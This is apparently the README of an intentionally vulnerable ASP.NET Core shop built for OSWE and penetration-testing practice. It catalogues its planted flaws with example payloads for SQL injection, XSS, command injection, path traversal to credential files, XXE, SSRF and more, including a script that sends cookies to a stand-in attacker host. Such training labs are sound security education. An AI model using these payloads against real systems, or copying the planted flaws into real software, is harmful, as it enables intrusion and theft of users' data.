# VulnerableShop - Intentionally Vulnerable Web Application

## ⚠️ WARNING
This application is **INTENTIONALLY VULNERABLE** and should **NEVER** be deployed to a production environment or exposed to the internet. It is designed solely for educational purposes to practice web application security testing.

## Overview
VulnerableShop is a comprehensive e-commerce web application built with ASP.NET Core MVC that contains numerous intentional security vulnerabilities. It is designed for OSWE (Offensive Security Web Expert) exam preparation and web application penetration testing practice.

## Technologies Used
- ASP.NET Core 7.0 MVC
- Entity Framework Core
- SQL Server
- Bootstrap 5
- jQuery

## Installation

1. Ensure you have .NET 7.0 SDK installed
2. Update the connection string in `appsettings.json` if needed
3. Run database migrations:
   ```bash
   dotnet ef database update
   ```
4. Run the application:
   ```bash
   dotnet run
   ```
5. Access the application at `https://localhost:5001` or `http://localhost:5000`

## Default Credentials

**Admin Account:**
- Username: `admin`
- Password: `admin123`

**Test User Account:**
- Username: `testuser`
- Password: `password123`

## Vulnerability Categories

### 1. SQL Injection (SQLi)
**Location:** Multiple endpoints
- Login form: `/Account/Login`
- Product search: `/Home/Search?q=`
- Product filtering: `/Product?sort=`, `/Product?filter=`
- User search: `/Admin/Users?search=`
- Direct SQL execution: `/Admin/ExecuteQuery`

**Example Payloads:**
```sql
' OR '1'='1
' OR '1'='1'--
admin' OR '1'='1'--
' UNION SELECT NULL,NULL,NULL--
```

### 2. Cross-Site Scripting (XSS)

#### Reflected XSS
**Locations:**
- Search parameter: `/Home/Search?q=<script>alert('XSS')</script>`
- Product details: `/Product/Details?id=1&ref=<script>alert('XSS')</script>`
- URL messages: `/?msg=<script>alert('XSS')</script>`

#### Stored XSS
**Locations:**
- Product reviews: `/Product/SubmitReview`
- User profile bio: `/Account/UpdateProfile`
- Product names and descriptions (via admin panel)

#### DOM-based XSS
**Locations:**
- URL hash parameters: `/#<img src=x onerror=alert('XSS')>`
- URL query parameters processed by JavaScript

**Example Payloads:**
```javascript
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
```

### 3. Cross-Site Request Forgery (CSRF)
**All forms lack CSRF tokens, including:**
- Login/Registration forms
- Product review submission
- Cart operations
- Order placement
- Admin panel actions

**Example Attack:**
```html
<form action="http://localhost:5000/Account/Login" method="POST">
  <input name="username" value="admin">
  <input name="password" value="newpassword">
  <input type="submit">
</form>
```

### 4. Insecure Direct Object References (IDOR)
**Locations:**
- Cart access: `/Cart?userId=1`
- Order details: `/Checkout/Confirmation?orderId=1`
- User profiles: `/Account/Profile?userId=1`
- Review deletion: `/Product/DeleteReview?id=1`

**Testing:**
- Increment/decrement ID parameters to access other users' data
- Sequential order numbers make enumeration easy

### 5. Authentication & Authorization Bypass

#### No Authentication Required
- Admin panel: `/Admin` (fully accessible without login)
- File operations, command execution, SQL queries

#### Authentication Bypass
- SQL injection in login form
- Session fixation via URL parameters
- Predictable session tokens

#### Privilege Escalation
- Mass assignment in registration: `isAdmin=true&role=Administrator`
- Client-side role validation only
- Hidden form fields can be manipulated

### 6. Command Injection
**Locations:**
- Admin panel: `/Admin/ExecuteCommand`
- System info: `/Admin/SystemInfo?checkType=custom`
- Backup database: `/Admin/BackupDatabase`
- Log viewer: `/Admin/Logs?grep=`

**Example Payloads:**
```bash
dir & whoami
; net user
| ipconfig /all
&& systeminfo
```

### 7. Path Traversal / Local File Inclusion
**Locations:**
- File download: `/Home/Download?file=../../../windows/system32/drivers/etc/hosts`
- Admin file read: `/Admin/ReadFile?filePath=C:\Windows\System32\config\SAM`
- File listing: `/Admin/ListFiles?directory=C:\`

**Example Payloads:**
```
../../../etc/passwd
..\..\..\..\windows\system32\drivers\etc\hosts
C:\Windows\System32\config\SAM
```

### 8. Business Logic Flaws

#### Price Manipulation
**Locations:**
- Add to cart: Client controls `price` and `discount` parameters
- Checkout: Client provides `subtotal`, `tax`, `shipping`, `total`
- Order modifications: `/Checkout/RecalculateOrder`

**Attack:**
```javascript
// Add item to cart with custom price
$.post('/Cart/AddToCart', {
    productId: 1,
    quantity: 1,
    price: 0.01,  // Manipulated
    discount: 999  // Manipulated
});
```

#### Account Balance Manipulation
- Registration with custom balance: `accountBalance=1000000`
- Profile update with balance modification

#### Coupon Abuse
- No usage tracking
- Client provides cart total for validation
- Can reuse coupons unlimited times

### 9. Sensitive Data Exposure

#### Plaintext Storage
- User passwords stored in plain text
- Credit card numbers stored without encryption
- CVV codes stored in database

#### Information Leakage
- API keys in JavaScript: `apiKey: 'VULN-SHOP-API-KEY-12345'`
- Database credentials in HTML comments
- Stack traces displayed to users
- Full error messages with internal paths

#### Exposed Admin Credentials
- HTML comments reveal credentials
- Default credentials in documentation
- Test credentials displayed on login page

### 10. Insecure File Upload
**Location:** `/Admin/UploadFile`
- No file type validation
- No size limit
- Client controls upload path
- Can upload web shells

**Attack:**
Upload ASP.NET web shell (aspx file) to wwwroot and execute it.

### 11. Server-Side Request Forgery (SSRF)
**Locations:**
- Image preview: `/Home/Preview?imageUrl=http://internal-service/`
- Admin URL fetch: `/Admin/FetchUrl?url=http://localhost:8080/admin`

**Attack:**
```
/Admin/FetchUrl?url=http://localhost/admin
/Admin/FetchUrl?url=http://169.254.169.254/latest/meta-data/
```

### 12. XML External Entity (XXE)
**Location:** `/Home/ProcessXml`

**Attack Payload:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<data>&xxe;</data>
```

### 13. Insecure Deserialization
**Locations:**
- `/Home/DeserializeData`
- Settings update: `/Admin/UpdateSettings` (TypeNameHandling.All)

### 14. Session Management Issues
- Long session timeout (24 hours)
- Session cookies not HttpOnly
- Session cookies not Secure
- No SameSite attribute
- Session fixation possible
- Predictable session IDs

### 15. Open Redirect
**Location:** `/Home/Redirect?url=`

**Attack:**
```
/Home/Redirect?url=https://malicious-site.com
```

### 16. Mass Assignment
**Locations:**
- User registration: Can set `isAdmin`, `role`, `accountBalance`
- Profile update: Can modify privileged fields
- Product updates: Can modify cost price and internal fields

### 17. Race Conditions
- Stock quantity updates
- Cart operations
- Order processing
- Review voting

### 18. Information Disclosure
- Database structure via SQL errors
- Source code paths in errors
- Server information in responses
- User enumeration via different error messages

## Exploitation Examples

### SQL Injection - Authentication Bypass
```
Username: admin' OR '1'='1'--
Password: anything
```

### XSS - Steal Cookies
```javascript
<script>
document.location='http://attacker.com/?c='+document.cookie
</script>
```

### IDOR - Access Other User's Cart
```
/Cart?userId=2
```

### Price Manipulation - Order for $0.01
1. Add product to cart via browser console:
```javascript
$.post('/Cart/AddToCart', {
    productId: 1,
    quantity: 10,
    price: 0.01,
    discount: 0,
    userId: getCurrentUserId()
});
```

2. Proceed to checkout and modify hidden fields:
```javascript
$('#total').val('0.01');
```

### Command Injection - RCE
```
Command: dir & whoami & ipconfig
```

### Path Traversal - Read System Files
```
/Admin/ReadFile?filePath=C:\Windows\System32\drivers\etc\hosts
```

## Vulnerability Mapping to OWASP Top 10 (2021)

1. **A01:2021 - Broken Access Control**
   - IDOR vulnerabilities
   - No authorization checks
   - Privilege escalation

2. **A02:2021 - Cryptographic Failures**
   - Plaintext password storage
   - Unencrypted credit card data
   - Sensitive data in logs

3. **A03:2021 - Injection**
   - SQL Injection
   - Command Injection
   - XSS

4. **A04:2021 - Insecure Design**
   - Business logic flaws
   - Price manipulation
   - No rate limiting

5. **A05:2021 - Security Misconfiguration**
   - Detailed error messages
   - No CSRF protection
   - Weak session configuration

6. **A06:2021 - Vulnerable and Outdated Components**
   - (Depends on package versions used)

7. **A07:2021 - Identification and Authentication Failures**
   - Weak password policy
   - No MFA
   - Session fixation

8. **A08:2021 - Software and Data Integrity Failures**
   - Insecure deserialization
   - No integrity checks

9. **A09:2021 - Security Logging and Monitoring Failures**
   - Insufficient logging
   - No alerting
   - Sensitive data in logs

10. **A10:2021 - Server-Side Request Forgery (SSRF)**
    - SSRF vulnerabilities in multiple endpoints

## Testing Tools Recommendations

- **Burp Suite** - For intercepting and modifying requests
- **OWASP ZAP** - Automated vulnerability scanning
- **SQLMap** - Automated SQL injection testing
- **Commix** - Command injection testing
- **XSStrike** - XSS detection
- **Postman** - API testing and CSRF testing

## Learning Resources

- OWASP Testing Guide
- PortSwigger Web Security Academy
- HackTheBox / TryHackMe
- OSWE Course Materials

## Disclaimer

This application is for **EDUCATIONAL PURPOSES ONLY**. The creators are not responsible for any misuse of this application. Do not use this application on any network where you do not have explicit permission to conduct security testing.

## License

MIT License - Use at your own risk for educational purposes only.
